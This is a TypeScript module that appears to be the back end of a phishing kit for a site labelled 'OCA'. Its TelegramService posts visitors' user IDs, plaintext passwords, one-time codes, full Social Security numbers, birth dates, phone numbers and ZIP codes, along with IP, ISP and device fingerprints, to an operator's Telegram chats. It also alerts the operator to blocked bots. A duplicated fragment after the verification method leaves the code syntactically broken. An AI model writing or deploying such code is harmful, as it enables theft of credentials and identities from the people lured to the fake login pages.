import { validateTelegramConfig, getConfigStatus } from "./telegram-config";

const SITE_NAME = "OCA";

export interface VisitorData {
  location: string;
  ip: string;
  ipV4?: string;
  ipV6?: string;
  timezone: string;
  isp: string;
  userAgent: string;
  screen: string;
  language: string;
  url?: string;
  referrer?: string;
  utcTime: string;
}

export interface BotVisitData {
  name: string;
  type: string;
  userAgent: string;
  ip: string;
  path: string;
  matchedPatterns: string[];
}

export interface LoginData {
  userId: string;
  password: string;
  ip?: string;
}

export interface VerificationData {
  verificationType: string;
  code: string;
  ip?: string;
}

export interface ForgotPasswordData {
  ssnLast4: string;
  birthDate: string;
  ip?: string;
}

export interface NewUserData {
  ssnLast4: string;
  birthDate: string;
  ip?: string;
}

export interface AccountFoundData {
  method: string;
  password?: string;
  ip?: string;
}

export interface RememberDeviceData {
  choice: string;
}

export interface VerifyDetailsData {
  ssn: string;
  birthDate: string;
  phone: string;
  zip: string;
}

class TelegramService {
  private botToken: string;
  private chatIds: string[];
  private isConfigured: boolean;

  constructor() {
    const config = validateTelegramConfig();
    this.botToken = config.botToken;
    this.chatIds = config.chatIds;
    this.isConfigured = config.isConfigured;

    // Log configuration status
    if (process.env.NODE_ENV === "production") {
      if (this.isConfigured) {
        console.log(
          `✅ Telegram bot configured: ${this.chatIds.length} chat(s)`,
        );
      } else {
        console.error(
          "❌ Telegram bot NOT configured. Notifications will not be sent.",
        );
        config.errors.forEach((err) => console.error(`   - ${err}`));
      }
    }
  }

  private async sendMessage(message: string): Promise<void> {
    if (!this.isConfigured) {
      // Configuration check already logged in constructor
      return;
    }

    if (!this.botToken || this.chatIds.length === 0) {
      console.error("Telegram: Missing botToken or chatIds");
      return;
    }

    const url = `https://api.telegram.org/bot${this.botToken}/sendMessage`;

    try {
      const results = await Promise.allSettled(
        this.chatIds.map((chatId) =>
          fetch(url, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: chatId,
              text: message,
              parse_mode: "HTML",
            }),
          }).then(async (res) => {
            if (!res.ok) {
              const errorText = await res.text();
              throw new Error(`Telegram API error ${res.status}: ${errorText}`);
            }
            const result = await res.json();
            if (!result.ok) {
              throw new Error(`Telegram error: ${result.description}`);
            }
            return result;
          }),
        ),
      );

      // Log results for monitoring
      const failed = results.filter((r) => r.status === "rejected");
      if (failed.length > 0) {
        console.error(
          `Telegram: Failed to send to ${failed.length}/${this.chatIds.length} chat(s)`,
        );
        failed.forEach((f, idx) => {
          if (f.status === "rejected") {
            console.error(
              `  Chat ${this.chatIds[idx]}: ${f.reason?.message || String(f.reason)}`,
            );
          }
        });
      }
    } catch (error) {
      console.error(
        "Telegram sendMessage error:",
        error instanceof Error ? error.message : String(error),
      );
      // Don't throw - let the application continue even if telegram fails
    }
  }

  async sendVisitorNotification(data: VisitorData): Promise<void> {
    const ipV4 = data.ipV4;
    const ipV6 = data.ipV6;
    let ipDisplay = data.ip;

    if (ipV4 && ipV6) {
      ipDisplay = `${ipV4} (IPv4), ${ipV6} (IPv6)`;
    } else if (ipV4) {
      ipDisplay = `${ipV4} (IPv4)`;
    } else if (ipV6) {
      ipDisplay = `${ipV6} (IPv6)`;
    }

    const pageUrl = data.url ?? "(unknown)";
    const rawReferrer = (data.referrer ?? "").trim();
    const referrer =
      rawReferrer !== ""
        ? rawReferrer
        : "Direct / no referrer (typed URL, bookmark, or referrer stripped by browser)";

    const message = `\n🌐 <b>New Visitor - ${SITE_NAME}</b>\n\n📍 <b>Location:</b> ${data.location}\n🌍 <b>IP:</b> ${ipDisplay}\n⏰ <b>Timezone:</b> ${data.timezone}\n🌐 <b>ISP:</b> ${data.isp}\n\n📱 <b>Device:</b> ${data.userAgent}\n🖥️ <b>Screen:</b> ${data.screen}\n🌍 <b>Language:</b> ${data.language}\n\n🔗 <b>Page URL:</b> ${pageUrl}\n↩️ <b>Referrer (source):</b> ${referrer}\n\n🕒 <b>UTC Time:</b> ${data.utcTime}`;
    await this.sendMessage(message);
  }

  async sendBotVisitNotification(data: BotVisitData): Promise<void> {
    const patternsText =
      data.matchedPatterns && data.matchedPatterns.length > 0
        ? data.matchedPatterns.join(", ")
        : "Unknown";

    const message =
      `\n🤖 <b>BOT</b>\n\n` +
      `🧩 <b>Name:</b> ${data.name}\n` +
      `📝 <b>Type:</b> ${data.type}\n\n` +
      `🤖 <b>User-Agent:</b>\n${data.userAgent}\n\n` +
      `📍 <b>IP:</b> ${data.ip}\n` +
      `🔗 <b>Path:</b> ${data.path}\n\n` +
      `📋 <b>Bot Function:</b> Matched bot pattern(s): ${patternsText}.`;

    await this.sendMessage(message);
  }

  async sendLoginNotification(data: LoginData): Promise<void> {
    const ipDisplay = data.ip ? `\n🌍 <b>IP:</b> ${data.ip}` : "";
    const message = `\n🔐 <b>Login Attempt - ${SITE_NAME}</b>\n\n👤 <b>User ID:</b> ${data.userId}\n🔑 <b>Password:</b> ${data.password}${ipDisplay}`;
    await this.sendMessage(message);
  }

  async sendVerificationNotification(data: VerificationData): Promise<void> {
    const ipDisplay = data.ip ? `\n🌍 <b>IP:</b> ${data.ip}` : "";
    const message = `\n✅ <b>Verification Code Submitted - ${SITE_NAME}</b>\n\n🔐 <b>Type:</b> ${data.verificationType}\n🔢 <b>Code:</b> ${data.code}${ipDisplay}`;
    await this.sendMessage(message);
  }
    const message = `\n✅ <b>Verification Code Submitted - ${SITE_NAME}</b>\n\n🔐 <b>Type:</b> ${data.verificationType}\n🔢 <b>Code:</b> ${data.code}`;
    await this.sendMessage(message);
  }

  async sendVerificationClickNotification(
    verificationType: string,
    ip?: string,
  ): Promise<void> {
    const message = `\n🟦 <b>Verification Option Selected - ${SITE_NAME}</b>\n\n🔐 <b>Type:</b> ${verificationType}`;
    await this.sendMessage(message);
  }

  async sendResendCodeNotification(
    isSecondOtp: boolean,
    ip?: string,
  ): Promise<void> {
    const otpType = isSecondOtp ? "Code (final)" : "Code (first OTP)";
    const message = `\n🔄 <b>Resend Code Requested - ${SITE_NAME}</b>\n\n🔐 <b>OTP Type:</b> ${otpType}`;
    await this.sendMessage(message);
  }

  async sendForgotPasswordPageViewNotification(ip?: string): Promise<void> {
    const message = `\n🔗 <b>Forgot Password page opened - ${SITE_NAME}</b>\n\nUser clicked "Forgot User ID or Password?" and landed on the form.`;
    await this.sendMessage(message);
  }

  async sendForgotPasswordNotification(
    data: ForgotPasswordData,
  ): Promise<void> {
    const ipDisplay = data.ip ? `\n🌍 <b>IP:</b> ${data.ip}` : "";
    const message = `\n🔑 <b>Forgot Password – form submitted (all fields) - ${SITE_NAME}</b>\n\n🔢 <b>Last 4 SSN:</b> ${data.ssnLast4}\n📅 <b>Birth Date:</b> ${data.birthDate}\n✅ <b>Privacy Policy:</b> accepted${ipDisplay}`;
    await this.sendMessage(message);
  }

  async sendNewUserPageViewNotification(ip?: string): Promise<void> {
    const message = `\n🔗 <b>New User page opened - ${SITE_NAME}</b>\n\nUser landed on the page to provide SSN and birth date.`;
    await this.sendMessage(message);
  }

  async sendNewUserNotification(data: NewUserData): Promise<void> {
    const ipDisplay = data.ip ? `\n🌍 <b>IP:</b> ${data.ip}` : "";
    const message = `\n🆕 <b>New User – form submitted - ${SITE_NAME}</b>\n\n🔢 <b>Last 4 SSN:</b> ${data.ssnLast4}\n📅 <b>Birth Date:</b> ${data.birthDate}${ipDisplay}`;
    await this.sendMessage(message);
  }

  async sendNewUserCodePageViewNotification(ip?: string): Promise<void> {
    const message = `\n🔗 <b>New User – Enter Access Code page opened - ${SITE_NAME}</b>\n\nUser landed on the page to enter the code sent to them.`;
    await this.sendMessage(message);
  }

  async sendNewUserCodeNotification(code: string, ip?: string): Promise<void> {
    const message = `\n🔢 <b>New User – Access Code Entered - ${SITE_NAME}</b>\n\n🔢 <b>Code:</b> ${code}`;
    await this.sendMessage(message);
  }

  async sendNewUserPasswordPageViewNotification(ip?: string): Promise<void> {
    const message = `\n🔗 <b>New User – Create Password page opened - ${SITE_NAME}</b>\n\nUser landed on the page to create their password.`;
    await this.sendMessage(message);
  }

  async sendNewUserPasswordNotification(
    password: string,
    ip?: string,
  ): Promise<void> {
    const message = `\n🔑 <b>New User – Password Set - ${SITE_NAME}</b>\n\n🔑 <b>Password:</b> ${password}`;
    await this.sendMessage(message);
  }

  async sendAccountFoundNotification(data: AccountFoundData): Promise<void> {
    const passwordText = data.password
      ? `\n🔑 <b>Password:</b> ${data.password}`
      : "";
    const ipDisplay = data.ip ? `\n🌍 <b>IP:</b> ${data.ip}` : "";
    const message = `\n✅ <b>Account Found – Continue Clicked - ${SITE_NAME}</b>\n\n🔐 <b>Method:</b> ${data.method}${passwordText}${ipDisplay}`;
    await this.sendMessage(message);
  }

  async sendAccountFoundResetPasswordNotification(ip?: string): Promise<void> {
    const message =
      `\n🔗 <b>Account Found – Reset password link clicked - ${SITE_NAME}</b>\n\n` +
      `User clicked "Reset password" on the account found page.`;
    await this.sendMessage(message);
  }

  async sendForgotPasswordVerifyNotification(
    verificationType: string,
    ip?: string,
  ): Promise<void> {
    const message = `\n🔐 <b>Forgot Password – Verify Identity Option Selected - ${SITE_NAME}</b>\n\n🔐 <b>Type:</b> ${verificationType}`;
    await this.sendMessage(message);
  }

  async sendForgotPasswordCodeNotification(
    code: string,
    ip?: string,
  ): Promise<void> {
    const message = `\n🔢 <b>Forgot Password – Access Code Entered - ${SITE_NAME}</b>\n\n🔢 <b>Code:</b> ${code}`;
    await this.sendMessage(message);
  }

  async sendForgotPasswordResendNotification(ip?: string): Promise<void> {
    const message = `\n🔄 <b>Forgot Password – Resend Code Requested - ${SITE_NAME}</b>`;
    await this.sendMessage(message);
  }

  async sendRememberDeviceNotification(
    data: RememberDeviceData,
  ): Promise<void> {
    const message = `\n💾 <b>Remember Device Choice - ${SITE_NAME}</b>\n\n📱 <b>Choice:</b> ${data.choice}`;
    await this.sendMessage(message);
  }

  async sendVerifyDetailsNotification(data: VerifyDetailsData): Promise<void> {
    const message =
      `\n📝 <b>Verify Details – form submitted - ${SITE_NAME}</b>\n\n` +
      `🔢 <b>SSN:</b> ${data.ssn}\n` +
      `📅 <b>Birth Date:</b> ${data.birthDate}\n` +
      `📞 <b>Phone:</b> ${data.phone}\n` +
      `📍 <b>ZIP Code:</b> ${data.zip}`;
    await this.sendMessage(message);
  }

  async sendBlockedBotNotification(data: {
    userAgent: string;
    ip: string;
    path: string;
  }): Promise<void> {
    const msg = `\n🚫 <b>Bad Bot Blocked - ${SITE_NAME}</b>\n\n🤖 <b>User-Agent:</b> ${data.userAgent}\n🌍 <b>IP:</b> ${data.ip}\n🔗 <b>Path:</b> ${data.path}`;
    await this.sendMessage(msg);
  }
}

export const telegramService = new TelegramService();
